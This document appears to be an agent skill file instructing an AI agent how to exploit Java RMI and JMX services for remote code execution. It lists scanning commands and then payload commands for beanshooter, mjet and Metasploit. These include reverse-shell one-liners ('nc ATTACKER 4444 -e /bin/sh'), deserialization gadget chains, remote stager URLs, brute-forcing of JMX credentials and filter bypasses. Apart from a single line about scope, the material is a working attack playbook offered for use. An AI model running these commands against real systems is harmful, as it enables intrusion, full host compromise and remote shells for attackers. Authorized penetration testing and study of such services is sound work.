---
name: java-rmi
description: "Java RMI / JMX exploitation. Use when a port speaks Java RMI (registry/DGC/Activator) or JMX, to enumerate bound objects and reach RCE."
metadata:
  user-invocable: "true"
---

# Java RMI

## Shortcut
Scan the port with remote-method-guesser (rmg) to classify it (Registry/DGC/Activator/JMX). For JMX, use beanshooter to enumerate MBeans and get RCE (MLet deploy, standard exec, or a deserialization gadget). For plain RMI registries, test remote-classloading and known deserialization gadgets.

## Detection
```bash
nmap -sV --script "rmi-dumpregistry,rmi-vuln-classloader" -p <PORT> <IP>
rmg scan <IP> --ports 0-65535
rmg enum <IP> <PORT>          # bound names + classes + known attack flags
```
- `rmi-vuln-classloader: VULNERABLE` or bound `jmxrmi` = likely RCE path.
- False positives: a hardened registry (no classloading, filtered deserialization) may only expose names. Confirm an attack flag/gadget actually fires.

## Payloads
JMX via beanshooter:
```ps1
beanshooter enum  <IP> <PORT>
beanshooter brute <IP> <PORT>                       # password-protected JMX
beanshooter standard <IP> <PORT> exec 'nc ATTACKER 4444 -e /bin/sh'
beanshooter deploy <IP> <PORT> ... --jar-file bean.jar --stager-url http://ATTACKER:8000
beanshooter serial <IP> <PORT> CommonsCollections6 "nc ATTACKER 4444 -e sh" --username admin --password admin
```
MLet via mjet (no JMX auth, target reaches your HTTP):
```ps1
jython mjet.py <IP> <PORT> install super_secret http://ATTACKER:8000 8000
jython mjet.py <IP> <PORT> command super_secret "id"
```
Metasploit: `use exploit/multi/misc/java_rmi_server; set RHOSTS/RPORT; run`.

## Bypasses
- Auth on JMX -> `beanshooter brute`, or deserialization gadget (`serial`) that bypasses method auth.
- Deserialization filters -> try multiple ysoserial gadget chains via rmg/beanshooter.

## Escalation & Impact
- RCE as the Java service account -> full host compromise. Prove with `id`/`hostname`; use a reverse shell only within scope.

## Tools
- [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser), [beanshooter](https://github.com/qtc-de/beanshooter), [mjet](https://github.com/mogwailabs/mjet), Metasploit, ysoserial.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Java%20RMI
- https://mogwailabs.de/en/blog/2019/04/attacking-rmi-based-jmx-services/
